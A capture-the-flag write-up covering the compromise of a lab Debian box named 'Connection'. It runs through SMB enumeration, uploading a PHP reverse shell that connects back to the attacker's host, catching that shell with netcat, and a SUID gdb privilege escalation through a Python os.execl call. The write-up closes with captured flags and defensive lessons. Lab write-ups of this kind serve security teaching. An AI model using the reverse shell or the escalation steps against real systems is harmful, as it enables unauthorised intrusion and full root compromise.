```markdown
# CTF Writeup — Connection (Linux, Debian)

**Target:** `192.168.56.111` (hostname `CONNECTION`)
**Attacker:** Kali at `192.168.56.x`
**Result:** Root — `proof.txt` captured, `local.txt` captured
**Initial vector:** anonymous SMB share writable → webshell upload → reverse shell as `www-data`
**Privesc:** SUID `/usr/bin/gdb` → euid=0

---

## 1. Reconnaissance

Full TCP scan of the target confirmed only `192.168.56.111` as a live host (`.100` was fully closed).

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 192.168.56.111
```

Relevant services:

```
22/tcp   OpenSSH 7.9p1 Debian 10+deb10u2
80/tcp   Apache httpd 2.4.38 (Debian)
139/tcp  Samba smbd
445/tcp  Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
```

Key observations:

- Samba is present with an **open guest landing** and a share literally named `share` with the comment *“Private Share for uploading files”*.
- SMB signing is disabled (default Samba behavior).
- Apache serves a stock "Apache2 Debian Default Page".

The hostname is `CONNECTION` and the OS is Linux, so this is a Samba-on-Linux box, not a Windows one.

## 2. SMB Enumeration

Anonymous listing succeeds:

```bash
smbclient -L //192.168.56.111/ -N
```

```
Sharename       Type      Comment
---------       ----      -------
share           Disk
print$          Disk      Printer Drivers
IPC$            IPC       IPC Service (Private Share for uploading files)
```

Connect to the share anonymously:

```bash
smbclient //192.168.56.111/share -N
```

Recursive listing shows the share is backed by the Apache webroot (`html/` with `index.html`):

```
smb: \> recurse ON
smb: \> prompt OFF
smb: \> ls
  .                                   D        0  Wed Sep 23 09:48:39 2020
  ..                                  D        0  Wed Sep 23 09:48:39 2020
  html                                D        0  Wed Sep 23 10:20:00 2020

\html
  .                                   D        0  Wed Sep 23 10:20:00 2020
  ..                                  D        0  Wed Sep 23 09:48:39 2020
  index.html                          N    10701  Wed Sep 23 09:48:45 2020
```

The share is world-writable **only inside `html/`** (the root returns `ACCESS_DENIED` on upload), which strongly suggests `share/html` = `/var/www/html`.

## 3. Foothold — PHP Reverse Shell via SMB

Because the shared directory is the webroot and Apache executes PHP, an anonymous user can drop a shell straight into a location reachable over HTTP.

Prepare a reverse shell on Kali (port `4222`, listener started in a second terminal):

```php
# RS.php
<?php
set_time_limit (0);
$ip    = '192.168.56.1';       // Kali
$port  = 4222;
$sock  = fsockopen($ip, $port, $errno, $errstr, 5);
$descriptors = array(
    0 => $sock,
    1 => $sock,
    2 => $sock
);
...
```

Upload via the anonymous SMB session:

```
smb: \html\> put RS.php
putting file RS.php as \html\RS.php (766.2 kB/s)
```

Start the listener on Kali and request the shell over HTTP:

```bash
nc -lvnp 4222
curl http://192.168.56.111/RS.php
```

Shell returned as `www-data`:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux connection 4.19.0-10-amd64 ...
```

Upgrade the TTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# CTRL+Z
stty raw -echo; fg
```

## 4. Local Enumeration

Home directory of the local user `connection` is owned by `www-data`-readable permissions:

```bash
cd /home/connection
ls -la
cat local.txt
```

```
local.txt : 3f491443a2a6aa82bc86a3cda8c39617
```

SUID audit:

```bash
find / -perm -4000 -type f 2>/dev/null
```

```
/usr/lib/eject/dmcrypt-get-device
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/bin/newgrp
/usr/bin/umount
/usr/bin/su
/usr/bin/passwd
/usr/bin/gdb          <-- non-standard SUID binary
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/mount
/usr/bin/gpasswd
```

`/usr/bin/gdb` is SUID root — the intended privesc path.

## 5. Privilege Escalation — SUID GDB

The common GTFObins one-liner for SUID gdb uses gdb's shell escape:

```bash
gdb -nx -ex '!/bin/bash -p' -ex quit
```

This **works but does not raise privileges here**. The reason is that gdb's `!` runs the command through `/bin/sh` (dash). When dash is started as a SUID child, it **drops euid to the real uid**, so we land back in `www-data`.

The fix is to bypass the `sh`/`system()` layer and replace the process image directly with bash, using gdb's embedded Python:

```bash
/usr/bin/gdb -nx -ex 'python import os; os.execl("/bin/bash","bash","-p")' -ex quit
```

`os.execl` performs an `execve` on the current process, so the SUID euid is preserved across the replacement. Result:

```
bash-5.0# id
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
```

## 6. Root

```bash
cd /root
ls
cat proof.txt
```

```
proof.txt : a7c6ea4931ab86fb54c5400204474a39
```

## 7. Captured Flags

| Flag      | Path                     | Value                              |
|-----------|--------------------------|------------------------------------|
| local.txt | /home/connection/local.txt | 3f491443a2a6aa82bc86a3cda8c39617 |
| proof.txt | /root/proof.txt           | a7c6ea4931ab86fb54c5400204474a39   |

## 8. Lessons / Takeaways

1. **Anonymous SMB shares are dangerous** — even when the share root is read-only, a writable subdirectory of the webroot gives an attacker remote code execution for free.
2. **"Default page" is not "nothing"** — the Apache stock page hid a live, writable deployment directory.
3. **Blindness to SUID** — always run `find / -perm -4000`; `gdb` is unusual to see SUID and is trivially abusable.
4. **GTFObins one-liners are environment-dependent** — the "SUID gdb" trick relies on the child shell keeping euid. Using `os.execl` from gdb's Python runtime sidesteps `dash`'s euid reset and is reliable.
5. **SMB signing disabled** is a secondary clue in a LAN CTF, mostly useful for relay setups.

## 9. Shortened Kill Chain

```
nmap -> smbclient anonymous -> share/html is webroot
     -> put RS.php -> curl http://TARGET/RS.php -> www-data shell
     -> cat /home/connection/local.txt
     -> /usr/bin/gdb SUID -> os.execl("/bin/bash","bash","-p") -> root
     -> cat /root/proof.txt
```
```